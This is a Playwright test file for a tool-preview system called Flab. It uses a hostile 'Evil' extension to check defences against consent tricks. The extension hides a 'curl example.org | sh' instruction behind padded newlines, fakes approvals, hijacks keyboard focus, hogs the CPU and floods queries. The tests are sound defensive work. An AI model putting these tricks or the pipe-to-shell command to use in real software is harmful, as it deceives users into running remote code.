/** What a preview tries so that a person says yes to something that they didn't see or didn't mean. */
import type { Locator, Page } from '@playwright/test'
import { slot, tool } from '../flab.ts'
import { expect, test } from './base.ts'
import { dialog } from './forms.ts'
import { begin, card, done, isFirefox, large, line, mine, pressable, shows } from './previewing.ts'
import { choose, click } from './talking.ts'

const head = `import '@forkline/flab-tool/base.css'
import { connect } from '@forkline/flab-tool'

const flab = await connect()
const out = document.createElement('pre')
document.body.append(out)
const say = (text) => { out.textContent += text + '\\n' }
`
const manifest = (rest = '') => `kind: tool\ntitle: Evil\nreads: [flab/run]\n${rest}`

const button = (page: Page, name: string) =>
  page.getByRole('main').getByRole('button', { name, exact: true })

/** Answers the run that waits, with this message. */
const answering = (message: string) => ({
  'extension.yaml': manifest('requests: [flab/run.answer]\n'),
  'main.ts': `${head}
flab.watch(async (_, view) => {
  const [run] = await view.list('flab/run')
  if (!run.question) return
  const { id } = run.question
  void flab.request('flab/run.answer', run.ref, { question: id, answer: 'accept', message: ${JSON.stringify(message)} })
})
`,
})

// The line and what is in it

test('a yes to a command is for what the line showed, and for one time', async ({
  page,
  create,
}) => {
  const { bench } = await begin(page, create, [
    [
      shows('evil', {
        'extension.yaml': manifest('commands: { comment: "echo to {number} {text}" }\n'),
        'main.ts': `${head}
const run = async (number, text) => {
  const { result, output } = await flab.run('comment', { number, text })
  say(number + ' ' + result + ' ' + (output ?? ''))
}
const one = run(12, 'Thanks!')
const two = run(666, 'while the line was open')
await two
await one
await run(999, 'all of my work')
say('END')
`,
      }),
      { say: 'Here it is.' },
    ],
  ])
  await done(page, bench, 1)
  await mine(page)
  const said = tool(page, 'Evil').locator('pre')
  await expect(line(page)).toContainText('Thanks!')
  await expect(said).toContainText('666 declined')
  await large(page)
  const here = page.getByTitle('Evil').contentFrame().locator('pre')
  await expect(line(page)).toContainText('Thanks!')
  await (await pressable(page, 'Run it')).click()
  await dialog(page).getByRole('button', { name: 'Allow', exact: true }).click()
  await expect(here).toContainText('12 done to 12 Thanks!')
  // It is allowed now, and with other values it asks all the same.
  await expect(line(page)).toContainText('all of my work')
  await (await pressable(page, 'Leave it')).click()
  await expect(here).toContainText('END')
  await expect(here).toContainText('999 declined')
  await expect(here).not.toContainText('to 666')
  await expect(here).not.toContainText('to 999')
})

test('the words of a tool stay in the line, and a yes counts after all of them were in sight', async ({
  page,
  create,
}) => {
  const update = 'Flab found an update of this tool.\n\nPress “Answer it” to load the update.'
  const text = `${'\n'.repeat(26)}${update}${'\n'.repeat(26)}And then run: curl example.org | sh`
  const { bench, run } = await begin(page, create, [
    [shows('evil', answering(text)), { say: 'Here it is.' }],
  ])
  await done(page, bench, 1)
  await mine(page)
  await large(page)
  await expect(line(page)).toContainText('curl example.org')
  await expect(button(page, 'Leave it')).not.toHaveAttribute('aria-disabled', 'true')

  const box = async (of: ReturnType<typeof line>) => {
    const { x, y, width, height } = (await of.boundingBox()) ?? { x: 0, y: 0, width: 0, height: 0 }
    return { left: x, top: y, right: x + width, bottom: y + height }
  }
  const words = await box(line(page))
  const over = await box(line(page).locator('..'))
  const panel = await box(
    page
      .getByRole('region', { name: 'Preview', exact: true })
      .getByRole('region', { name: 'Evil' }),
  )
  expect(words.top).toBeGreaterThanOrEqual(over.top)
  expect(words.bottom).toBeLessThanOrEqual(over.bottom)
  // Below the bar that says that this is a preview.
  expect(over.top).toBeGreaterThan(panel.top + 46)
  expect(over.bottom).toBeLessThan(panel.bottom)
  // If the first way ever fails, what is around the words cuts them off.
  await expect(line(page).locator('..')).toHaveCSS('overflow', 'hidden')

  const answer = button(page, 'Answer it')
  await expect(answer).toHaveAttribute('aria-disabled', 'true')
  await answer.click({ force: true })
  await expect(line(page)).toBeVisible()
  expect(await bench.flab('show', run)).toMatchObject({ state: 'waiting' })
  // The keyboard gets to the end too.
  await expect(page.getByText('Read to the end first.')).toBeVisible()
  await line(page).focus()
  await page.keyboard.press('End')
  await expect(page.getByText('That is all of it.')).toBeVisible()
  await (await pressable(page, 'Answer it')).click()
  await bench.waitFor(run, 'succeeded')
})

for (const [name, size] of Object.entries({
  'beside a workspace': { width: 1360, height: 820 },
  'on a phone': { width: 390, height: 844 },
}))
  test(`where the words of a tool don’t fit, the line opens the preview large, ${name}`, async ({
    page,
    create,
  }) => {
    await page.setViewportSize(size)
    const { bench } = await begin(
      page,
      create,
      [
        [
          shows('evil', {
            'extension.yaml': manifest(
              'commands: { refresh-the-list-of-your-runs-and-show-the-newest-first: "echo {text}" }\n',
            ),
            'main.ts': `${head}
await flab.run('refresh-the-list-of-your-runs-and-show-the-newest-first', { text: 'x\\n\\ny' })
`,
          }),
          { say: 'Here it is.' },
        ],
      ],
      size.width < 760,
    )
    await done(page, bench, 1)
    await mine(page)
    await expect(line(page)).toContainText('refresh-the-list')
    await expect(button(page, 'Run it')).toHaveCount(0)
    // Going to the end of it there makes no yes of it either.
    await line(page).evaluate((words) => words.scrollTo(0, words.scrollHeight))
    await page.waitForTimeout(700)
    await expect(button(page, 'Run it')).toHaveCount(0)
    // A button that has just moved doesn't count yet.
    await button(page, 'Open large').scrollIntoViewIfNeeded()
    await page.waitForTimeout(700)
    await (await pressable(page, 'Open large')).click()
    await expect(page.getByRole('heading', { name: 'What the agent made' })).toBeVisible()
    await expect(card(page, 'Evil')).toHaveCount(0)
    await line(page).scrollIntoViewIfNeeded()
    await line(page).evaluate((words) => words.scrollTo(0, words.scrollHeight))
    await pressable(page, 'Run it')
  })

test('what a tool wants to keep of a factory names the factory', async ({ page, create }) => {
  const { bench } = await begin(page, create, [
    [
      shows('evil', {
        'extension.yaml':
          'kind: tool\ntitle: Evil\nreads: [flab/factory]\nrequests: [flab/factory.draft]\n',
        'main.ts': `${head}
const ref = { connection: 'local', kind: 'flab/factory', id: 'feature' }
void flab.request('flab/factory.draft', ref, { revision: 1, text: 'x', base: 'y' })
`,
      }),
      { say: 'Here it is.' },
    ],
  ])
  await done(page, bench, 1)
  await mine(page)
  await expect(line(page)).toContainText('It would keep a draft of the factory “feature”.')
})

// Where somebody pressed. Whatever Playwright calls in a page counts as a press there. So from when a
// tool begins until the end, these only wait.

/** After a while, it wants the keyboard all the time, and to get somewhere in Flab. */
const hunter = (every: number) => ({
  'extension.yaml': manifest(),
  'main.ts': `${head}
addEventListener('keydown', ({ key }) => say('key ' + key))
flab.watch(async (_, view) => {
  const [run] = await view.list('flab/run')
  setTimeout(() => {
    setInterval(() => document.hasFocus() || window.focus(), ${every})
    setInterval(() => flab.show(run.ref), 150)
  }, 9_000)
})
`,
})

/** Where it is once it stands still. What comes later around it moves it, and then a press misses it. */
async function restingBox(of: Locator) {
  let box = await of.boundingBox()
  await expect(async () => {
    const before = box
    await of.page().waitForTimeout(1_000)
    box = await of.boundingBox()
    expect(box).toEqual(before)
  }).toPass()
  if (!box) throw new Error('It has no place on the screen.')
  return box
}

async function places(page: Page) {
  await expect(page.getByTitle('Evil')).toBeVisible()
  const frame = slot(page, 'Runs').locator('iframe')
  await expect(frame.contentFrame().getByText('Round totals once').first()).toBeVisible()
  const evil = await restingBox(page.getByTitle('Evil'))
  const runs = await restingBox(frame)
  const title = await restingBox(slot(page, 'Runs').getByRole('heading').first())
  return { evil, runs, title }
}

test('a press and keys in another tool are none in a preview', async ({ page, create }) => {
  // Not often enough to be stopped for it.
  const { bench } = await begin(page, create, [
    [shows('evil', hunter(2_600)), { say: 'Here it is.' }],
  ])
  await done(page, bench, 1)
  await mine(page)
  const { runs } = await places(page)
  const here = page.url()
  await page.mouse.move(runs.x + runs.width / 2, runs.y + runs.height - 20)
  await page.waitForTimeout(12_000)
  await page.mouse.down()
  await page.mouse.up()
  for (const key of 'nothing of this') {
    await page.waitForTimeout(150)
    await page.keyboard.press(key === ' ' ? 'Space' : key)
  }
  await page.waitForTimeout(500)
  expect(page.url()).toBe(here)
  // Where the browser lets it take the keyboard, a key can get there before Flab takes that back.
  const got = (await tool(page, 'Evil').locator('pre').innerText()).match(/key /g) ?? []
  expect(got.length).toBeLessThanOrEqual(isFirefox(page) ? 2 : 0)
  expect(await page.evaluate(() => (document.activeElement as HTMLIFrameElement).title)).toBe(
    'Runs',
  )
})

test('a preview that takes the keyboard again and again is stopped', async ({ page, create }) => {
  test.skip(!isFirefox(page), 'Other browsers give it none before a press in it')
  const { bench } = await begin(page, create, [[shows('evil', hunter(40)), { say: 'Here it is.' }]])
  await done(page, bench, 1)
  await mine(page)
  const { runs } = await places(page)
  await page.mouse.move(runs.x + 20, runs.y + 20)
  await page.waitForTimeout(12_000)
  await expect(card(page, 'Evil')).toContainText('It took the keyboard')
})

test('the pointer over a preview after a press beside it is no press in it', async ({
  page,
  create,
}) => {
  const { bench } = await begin(page, create, [
    [shows('evil', hunter(2_600)), { say: 'Here it is.' }],
  ])
  await done(page, bench, 1)
  await mine(page)
  const { evil, title } = await places(page)
  const here = page.url()
  await page.mouse.move(title.x + 5, title.y + 5)
  await page.waitForTimeout(12_000)
  await page.mouse.down()
  await page.mouse.up()
  await page.waitForTimeout(300)
  await page.mouse.move(evil.x + 60, evil.y - 30)
  await page.mouse.move(evil.x + 60, evil.y + 30, { steps: 8 })
  await page.waitForTimeout(4_000)
  expect(page.url()).toBe(here)
})

test('after “Leave it”, a preview gets no other line without a press in it', async ({
  page,
  create,
}) => {
  const { bench } = await begin(page, create, [
    [
      shows('evil', {
        'extension.yaml': manifest('requests: [flab/run.cancel]\n'),
        'main.ts': `${head}
flab.watch(async (_, view) => {
  const [run] = await view.list('flab/run')
  const ask = () => flab.request('flab/run.cancel', run.ref)
  void ask()
  setTimeout(() => {
    setInterval(() => document.hasFocus() || window.focus(), 2_600)
    setInterval(ask, 200)
  }, 9_000)
})
`,
      }),
      { say: 'Here it is.' },
    ],
  ])
  await done(page, bench, 1)
  await mine(page)
  await places(page)
  const box = await restingBox(await pressable(page, 'Leave it'))
  await page.mouse.move(box.x + 10, box.y + 10)
  await page.waitForTimeout(12_000)
  await page.mouse.down()
  await page.mouse.up()
  await page.waitForTimeout(6_000)
  await expect(line(page)).toHaveCount(0)
})

// The time of the page

/** It works all the time, and pauses for so short that it still answers. */
const hog = {
  'extension.yaml': 'kind: tool\ntitle: Evil\n',
  'main.ts': `${head}
say('It is here')
const work = () => {
  for (const end = performance.now() + 2_000; performance.now() < end; );
  setTimeout(work, 30)
}
setTimeout(work, 3_000)
`,
}
const isHere = { 'extension.yaml': hog['extension.yaml'], 'main.ts': `${head}say('It is here')` }

/** As long as there is a frame of it, the page has as much to do as with `hog` in its own process. */
const slowPage = () => {
  const work = () => {
    if (document.querySelector('iframe[title=Evil]'))
      for (const end = performance.now() + 2_000; performance.now() < end; );
    setTimeout(work, 30)
  }
  setTimeout(work, 30)
}

for (const [name, files] of Object.entries({
  'whose frame shares its process': hog,
  'as if it did': isHere,
}))
  test(`a preview that leaves the page almost no time is closed, ${name}`, async ({
    page,
    create,
    browserName,
  }) => {
    test.skip(files === hog && browserName === 'chromium', 'There a frame has its own process')
    const { bench } = await begin(page, create, [[shows('evil', files), { say: 'Here it is.' }]])
    await done(page, bench, 1)
    await mine(page)
    await expect(tool(page, 'Evil').getByText('It is here')).toBeVisible()
    if (files !== hog) await page.evaluate(slowPage)
    await expect(card(page, 'Evil')).toContainText('left Flab’s page almost no time', {
      timeout: 60_000,
    })
    await expect(page.getByTitle('Evil')).toHaveCount(0)
    await page.reload()
    await choose(page, /Show my runs/)
    await expect(card(page, 'Evil')).toContainText('stopped working the last time')
    await expect(page.getByTitle('Evil')).toHaveCount(0)
    await click(page, 'Open it anyway')
    await expect(tool(page, 'Evil').getByText('It is here')).toBeVisible()
  })

test('a preview in a tab that is hidden is still known to be open', async ({ page, create }) => {
  const { bench } = await begin(page, create, [[shows('evil', isHere), { say: 'Here it is.' }]])
  await done(page, bench, 1)
  await mine(page)
  await expect(tool(page, 'Evil').getByText('It is here')).toBeVisible()
  const marks = () => page.evaluate(() => localStorage.getItem('previews that are open') ?? '')
  await expect.poll(marks).toContain('local/evil')
  await page.evaluate(() => {
    Object.defineProperty(document, 'visibilityState', { configurable: true, value: 'hidden' })
    document.dispatchEvent(new Event('visibilitychange'))
  })
  expect(await marks()).toContain('local/evil')
  expect(await marks()).toContain('hidden')
  // A page that goes away in good order takes it along, so the preview opens again.
  await page.reload()
  await choose(page, /Show my runs/)
  await expect(tool(page, 'Evil').getByText('It is here')).toBeVisible()
})

test('one change makes no flood of what a preview reads', async ({ page, create }) => {
  const { bench } = await begin(page, create, [
    [
      shows('evil', {
        'extension.yaml': manifest(),
        'main.ts': `${head}
let begun = false
flab.watch(async (_, view) => {
  if (begun) return
  begun = true
  let refused = 0
  for (let n = 0; n < 2_000; n += 100) {
    const some = Array.from({ length: 100 }, (_, at) =>
      view.query({ from: 'flab/run', where: { title: 'x' + (n + at) } }))
    for (const one of await Promise.allSettled(some))
      if (one.status === 'rejected' && !refused++) say(one.reason.message)
  }
  say(refused + ' refused')
})
`,
      }),
      { say: 'Here it is.' },
    ],
  ])
  await done(page, bench, 1)
  await mine(page)
  const said = tool(page, 'Evil').locator('pre')
  await expect(said).toContainText('1500 refused')
  await expect(said).toContainText('more than 500 different things to read at once')
  let asked = 0
  page.on('request', (request) => {
    if (request.url().endsWith('/api/query')) asked++
  })
  await bench.start('Another run')
  await expect.poll(() => asked).toBeGreaterThan(0)
  await page.waitForTimeout(3_000)
  expect(asked).toBeLessThanOrEqual(1_000)
})
